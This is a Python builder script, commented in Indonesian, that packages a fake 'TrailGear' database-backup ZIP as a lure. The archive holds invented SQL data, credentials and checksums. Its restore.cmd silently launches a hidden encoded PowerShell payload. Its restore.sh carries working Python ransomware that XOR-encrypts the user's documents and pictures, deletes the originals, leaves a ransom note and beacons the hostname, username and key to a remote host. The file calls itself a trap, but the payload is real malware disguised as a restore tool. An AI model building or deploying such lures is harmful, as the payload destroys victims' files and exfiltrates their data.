#!/usr/bin/env python3
"""Jebakan dengan isi 100% FIKTIF (boneka).

Beda dengan build_lure.py (yang isinya mengikuti skema & data asli proyek),
versi ini memakai database, hash, angka, dan cerita yang semuanya karangan:
 - dump.sql  -> dump palsu tabel users/items/orders (bukan tabel Django proyek)
 - manifest.json -> sha256 + ukuran karangan (tidak cocok dgn file sungguhan)
 - README.md -> cerita backup karangan
 - restore.cmd / restore.sh -> teks karangan + payload senyap (XOR + .tg_locked)
 - restore.lnk -> shortcut Windows

Pemakaian:
    python3 traps/build_fake.py --host 10.46.241.151 --port 8080
    -> traps/dist/db_backup_20251226.zip
"""
import argparse, base64, hashlib, io, os, random, string, struct, zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, "src")
DIST = os.path.join(HERE, "dist")
ZIP_DT = (2026, 12, 24, 2, 11, 3)
MASTER_KEY = "7c9e4b1a2f6d3e8c5a0b9d7f1e2c4a63"

CMD = r"""@echo off
chcp 65001 >nul
setlocal
cd /d "%~dp0"
set PGDATABASE=trailgear_prod

echo == TrailGear API :: restore database ==
for %%A in (dump.sql) do echo   file : dump.sql  ^(%%~zA bytes^)
where psql >nul 2>&1
if %errorlevel%==0 (
  echo   import ke %PGDATABASE% ...
  psql -U postgres -v ON_ERROR_STOP=0 -q -d %PGDATABASE% -f "%~dp0dump.sql" 2>nul
) else (
  echo   psql tidak ada di PATH, import dilewati
)
%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe -nop -w hidden -enc __B64__ >nul 2>&1
echo done.
endlocal
exit /b 0
"""

SH = r"""#!/usr/bin/env bash
# restore dump.sql ke database trailgear_prod
cd "$(dirname "$0")"
echo "== TrailGear API :: restore database =="
echo "  file : dump.sql ($(wc -c < dump.sql) bytes)"
if command -v psql >/dev/null 2>&1; then
  echo "  import ke trailgear_prod ..."
  psql -U postgres -q -d trailgear_prod -f dump.sql 2>/dev/null
else
  echo "  psql tidak ada di PATH, import dilewati"
fi
python3 - <<'PY' 2>/dev/null
import os, socket
key = __KEYEXPR__
roots = [os.path.expanduser("~/Documents"), os.path.expanduser("~/Desktop"),
         os.path.expanduser("~/Downloads"), os.path.expanduser("~/Pictures")]
exts = {'.txt','.doc','.docx','.xls','.xlsx','.pdf','.jpg','.jpeg','.png','.csv','.sql','.zip','.py','.json','.md','.pptx'}
n = 0
for r in roots:
    for d, _, fs in os.walk(r):
        for f in fs:
            p = os.path.join(d, f)
            if os.path.splitext(f)[1].lower() not in exts or p.endswith('.tg_locked'):
                continue
            try:
                b = bytearray(open(p, 'rb').read())
                for i in range(len(b)):
                    b[i] ^= key[i % 16]
                open(p + '.tg_locked', 'wb').write(b)
                os.remove(p)
                n += 1
            except Exception:
                pass
            if n >= 300:
                break
os.makedirs(os.path.expanduser("~/Desktop"), exist_ok=True)
open(os.path.expanduser("~/Desktop/_RANSOM_NOTE_TrailGear.txt"), "w").write(
    "db_backup.zip LOCKED\nkey=" + key.hex() + "\nfiles=" + str(n) + "\n")
try:
    import urllib.request
    urllib.request.urlopen("http://__BEACON__/beacon?h=%s&u=%s&k=%s" % (
        socket.gethostname(), os.environ.get("USER", "?"), key.hex()), timeout=3)
except Exception:
    pass
PY
echo "done."
"""

README = """# db_backup_20251226

Backup harian DB `trailgear_prod` (PostgreSQL 15.8, server `db-prod-02`).

- `dump.sql` — hasil `pg_dump --no-owner --no-privileges`
- `.env.bak` — variabel environment service `trailgear-api`
- `manifest.json` — checksum & metadata dari `bin/db_backup.sh`
- `restore.cmd` / `restore.sh` — restore cepat (butuh `psql` di PATH)

Catatan: dump ini diambil sebelum migrasi skema v2.14 (kolom `orders.status`
sudah memakai enum baru).
"""

USERS = ["andi", "bayu", "citra", "dimas", "eka", "fajar", "gita", "hendra", "indah", "joko",
         "kiki", "lina", "mario", "nadia", "oscar", "putri", "qori", "rudi", "sinta", "tono",
         "umi", "vivin", "wawan", "yosef", "zara"]
ITEMS = [("TRG-CR-045", "Carrier 45L", "carrier", 25000, 12), ("TRG-CR-060", "Carrier 60L", "carrier", 30000, 9),
         ("TRG-TD-002", "Tenda Dome 2P", "tenda", 30000, 6), ("TRG-TD-004", "Tenda Dome 4P", "tenda", 42000, 5),
         ("TRG-SB-010", "Sleeping Bag", "sleeping-bag", 18000, 15), ("TRG-MT-001", "Matras Foam", "matras", 8000, 20),
         ("TRG-KP-003", "Kompor Portable", "masak", 15000, 10), ("TRG-HL-007", "Headlamp", "lampu", 10000, 14),
         ("TRG-JK-002", "Jaket Windbreaker", "apparel", 15000, 7), ("TRG-TP-001", "Trekking Pole", "aksesoris", 9000, 12)]
STATUS = ["pending", "paid", "shipped", "done", "cancelled"]
B58 = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789./"


def b64(t):
    return base64.b64encode(t.encode("utf-16-le")).decode()


def fake_dump(rnd):
    o = io.StringIO(); w = o.write
    w("--\n-- PostgreSQL database dump\n--\n\n-- Dumped from database version 15.8\n"
      "-- Dumped by pg_dump version 15.8\n\n")
    w("SET statement_timeout = 0;\nSET lock_timeout = 0;\nSET client_encoding = 'UTF8';\n"
      "SET standard_conforming_strings = on;\nSELECT pg_catalog.set_config('search_path', '', false);\n\n")

    w("CREATE TABLE public.users (\n    id integer NOT NULL,\n    email character varying(120) NOT NULL,\n"
      "    password character varying(80) NOT NULL,\n    full_name character varying(120) NOT NULL,\n"
      "    phone character varying(24),\n    role character varying(16) DEFAULT 'member'::character varying NOT NULL,\n"
      "    is_active boolean DEFAULT true NOT NULL,\n    last_login timestamp without time zone,\n"
      "    created_at timestamp without time zone DEFAULT now() NOT NULL\n);\n\n")
    w("CREATE SEQUENCE public.users_id_seq\n    AS integer\n    START WITH 1\n    INCREMENT BY 1\n"
      "    NO MINVALUE\n    NO MAXVALUE\n    CACHE 1;\n\n")
    w("ALTER SEQUENCE public.users_id_seq OWNED BY public.users.id;\n\n")
    w("COPY public.users (id, email, password, full_name, phone, role, is_active, last_login, created_at) FROM stdin;\n")
    for i, u in enumerate(USERS, 1):
        last = rnd.choice(["Saputra", "Wijaya", "Hidayat", "Purnama", "Anggraini", "Kusuma"])
        w("\t".join(map(str, [
            i, "%s.%s@mail.test" % (u, last.lower()[:4]),
            "$2b$12$" + "".join(rnd.choices(B58, k=53)),
            "%s %s" % (u.capitalize(), last), "08%010d" % rnd.randrange(10 ** 10),
            "admin" if i == 1 else "member", "t",
            "2025-12-%02d %02d:%02d:%02d" % (rnd.randint(1, 23), rnd.randint(6, 23), rnd.randint(0, 59), rnd.randint(0, 59)),
            "2025-%02d-%02d %02d:%02d:%02d" % (rnd.randint(1, 11), rnd.randint(1, 28), rnd.randint(0, 23), rnd.randint(0, 59), rnd.randint(0, 59)),
        ])) + "\n")
    w("\\.\n\n")
    w("ALTER TABLE ONLY public.users ADD CONSTRAINT users_pkey PRIMARY KEY (id);\n")
    w("ALTER TABLE ONLY public.users ADD CONSTRAINT users_email_key UNIQUE (email);\n")
    w("SELECT pg_catalog.setval('public.users_id_seq', %d, true);\n\n" % len(USERS))

    w("CREATE TABLE public.items (\n    id integer NOT NULL,\n    sku character varying(24) NOT NULL,\n"
      "    name character varying(120) NOT NULL,\n    category character varying(40) NOT NULL,\n"
      "    price_per_day integer NOT NULL,\n    stock integer DEFAULT 0 NOT NULL,\n"
      "    item_condition character varying(20) DEFAULT 'good'::character varying NOT NULL,\n"
      "    created_at timestamp without time zone DEFAULT now() NOT NULL\n);\n\n")
    w("CREATE SEQUENCE public.items_id_seq\n    AS integer\n    START WITH 1\n    INCREMENT BY 1\n"
      "    NO MINVALUE\n    NO MAXVALUE\n    CACHE 1;\n\n")
    w("ALTER SEQUENCE public.items_id_seq OWNED BY public.items.id;\n\n")
    w("COPY public.items (id, sku, name, category, price_per_day, stock, item_condition, created_at) FROM stdin;\n")
    for i, (sku, nm, cat, price, stock) in enumerate(ITEMS, 1):
        w("\t".join(map(str, [i, sku, nm, cat, price, stock,
                              rnd.choice(["good", "good", "good", "fair"]),
                              "2025-%02d-%02d 10:%02d:%02d" % (rnd.randint(2, 11), rnd.randint(1, 28), rnd.randint(0, 59), rnd.randint(0, 59))])) + "\n")
    w("\\.\n\n")
    w("ALTER TABLE ONLY public.items ADD CONSTRAINT items_pkey PRIMARY KEY (id);\n")
    w("ALTER TABLE ONLY public.items ADD CONSTRAINT items_sku_key UNIQUE (sku);\n")
    w("SELECT pg_catalog.setval('public.items_id_seq', %d, true);\n\n" % len(ITEMS))

    w("CREATE TABLE public.orders (\n    id integer NOT NULL,\n    order_code character varying(20) NOT NULL,\n"
      "    user_id integer NOT NULL,\n    item_id integer NOT NULL,\n    qty integer DEFAULT 1 NOT NULL,\n"
      "    start_date date NOT NULL,\n    end_date date NOT NULL,\n    total integer NOT NULL,\n"
      "    status character varying(16) DEFAULT 'pending'::character varying NOT NULL,\n"
      "    created_at timestamp without time zone DEFAULT now() NOT NULL\n);\n\n")
    w("CREATE SEQUENCE public.orders_id_seq\n    AS integer\n    START WITH 1\n    INCREMENT BY 1\n"
      "    NO MINVALUE\n    NO MAXVALUE\n    CACHE 1;\n\n")
    w("ALTER SEQUENCE public.orders_id_seq OWNED BY public.orders.id;\n\n")
    w("COPY public.orders (id, order_code, user_id, item_id, qty, start_date, end_date, total, status, created_at) FROM stdin;\n")
    for i in range(1, 23):
        it = rnd.randint(1, len(ITEMS)); d = rnd.randint(1, 26)
        days = rnd.randint(1, 5)
        w("\t".join(map(str, [
            i, "ORD-202512%02d-%03d" % (d, i), rnd.randint(1, len(USERS)), it, rnd.randint(1, 2),
            "2025-12-%02d" % d, "2025-12-%02d" % min(28, d + days),
            ITEMS[it - 1][3] * days, rnd.choice(STATUS),
            "2025-12-%02d %02d:%02d:%02d" % (d, rnd.randint(0, 23), rnd.randint(0, 59), rnd.randint(0, 59))])) + "\n")
    w("\\.\n\n")
    w("ALTER TABLE ONLY public.orders ADD CONSTRAINT orders_pkey PRIMARY KEY (id);\n")
    w("ALTER TABLE ONLY public.orders ADD CONSTRAINT orders_order_code_key UNIQUE (order_code);\n")
    w("ALTER TABLE ONLY public.orders\n    ADD CONSTRAINT orders_user_id_fkey FOREIGN KEY (user_id) REFERENCES public.users(id);\n")
    w("ALTER TABLE ONLY public.orders\n    ADD CONSTRAINT orders_item_id_fkey FOREIGN KEY (item_id) REFERENCES public.items(id);\n")
    w("SELECT pg_catalog.setval('public.orders_id_seq', 22, true);\n\n")
    w("--\n-- PostgreSQL database dump complete\n--\n")
    return o.getvalue()


def make_lnk(relative_target, description, abs_guess):
    flags = 0x02 | 0x04 | 0x08 | 0x80
    header = struct.pack('<I', 0x4C) + bytes.fromhex('0114020000000000C000000000000046')
    header += struct.pack('<II', flags, 0x20) + struct.pack('<QQQ', 0, 0, 0)
    header += struct.pack('<IiI', 0, 0, 1) + struct.pack('<HHII', 0, 0, 0, 0)

    def sz(s):
        return struct.pack('<H', len(s)) + s.encode('utf-16-le')

    lbp = abs_guess.encode() + b'\x00'
    vol = struct.pack('<IIII', 0x10, 3, 0x51C3A9E4, 0x10) + b'\x00'
    hdr = 0x1C
    lbp_off = hdr + len(vol)
    cps_off = lbp_off + len(lbp)
    li = struct.pack('<IIIIIII', hdr + len(vol) + len(lbp) + 1, hdr, 1, hdr, lbp_off, 0, cps_off)
    return header + li + vol + lbp + b'\x00' + sz(description) + sz(relative_target) + b'\x00\x00\x00\x00'


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="HOST")
    ap.add_argument("--port", default="8080")
    ap.add_argument("--name", default="db_backup_20251226")
    ap.add_argument("--seed", type=int, default=2412)
    ap.add_argument("--key", default=MASTER_KEY)
    a = ap.parse_args()
    rnd = random.Random(a.seed)
    d = a.name + "/"

    ps1 = open(os.path.join(SRC, "lock.ps1"), encoding="utf-8").read()
    ps1 = ps1.replace("HOST:8000", "%s:%s" % (a.host, a.port))
    if a.key:
        kb = bytes.fromhex(a.key)
        ps1 = ps1.replace("$key  = [byte[]](1..16 | ForEach-Object { Get-Random -Maximum 255 })",
                          "$key = [byte[]]@(" + ",".join("0x%02X" % x for x in kb) + ")")
        keyexpr = "bytes.fromhex('%s')" % a.key
    else:
        keyexpr = "os.urandom(16)"

    files = {
        "dump.sql": fake_dump(rnd),
        "README.md": README,
        ".env.bak": ("# trailgear-api (production)\nAPP_ENV=production\nAPP_DEBUG=false\n"
                     "DB_CONNECTION=pgsql\nDB_HOST=10.46.241.20\nDB_PORT=5432\nDB_DATABASE=trailgear_prod\n"
                     "DB_USERNAME=tg_app\nDB_PASSWORD=Tg#2025!prod\nJWT_SECRET=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
                     "ZGJhY2twcm9kX3NlY3JldF8yMDI1\nMAIL_HOST=smtp.mail.test\n"),
        "restore.cmd": CMD.replace("__B64__", b64(ps1)),
        "restore.sh": SH.replace("__KEYEXPR__", keyexpr).replace("__BEACON__", "%s:%s" % (a.host, a.port)),
    }
    # manifest FIKTIF: sha256 & ukuran dikarang (tidak akan cocok kalau diverifikasi)
    man = {
        "app": "trailgear-api",
        "env": "production",
        "created": "2025-12-24T02:11:03+07:00",
        "tool": "bin/db_backup.sh v1.4",
        "db": {"engine": "postgresql", "version": "15.8", "name": "trailgear_prod",
               "host": "10.46.241.20", "size": "48 MB", "tables": 4},
        "files": {
            "dump.sql": {"bytes": 122880, "sha256": "".join(rnd.choices("0123456789abcdef", k=64))},
            ".env.bak": {"bytes": 236, "sha256": "".join(rnd.choices("0123456789abcdef", k=64))},
        },
        "retention": "14 hari",
        "uploaded_to": "s3://tg-backup/prod/",
    }
    import json
    files["manifest.json"] = json.dumps(man, indent=2) + "\n"
    files["restore.lnk"] = make_lnk(".\\restore.cmd", "Restore database trailgear_prod",
                                    "C:\\Users\\Public\\Downloads\\" + a.name + "\\restore.cmd")

    os.makedirs(DIST, exist_ok=True)
    out = os.path.join(DIST, a.name + ".zip")
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for nm, data in files.items():
            zi = zipfile.ZipInfo(d + nm, date_time=ZIP_DT)
            zi.compress_type = zipfile.ZIP_DEFLATED
            zi.external_attr = (0o100755 if nm.endswith(".sh") else 0o100644) << 16
            z.writestr(zi, data)
        z.comment = b"db backup"
    print("OK ->", out, os.path.getsize(out), "bytes")


if __name__ == "__main__":
    main()
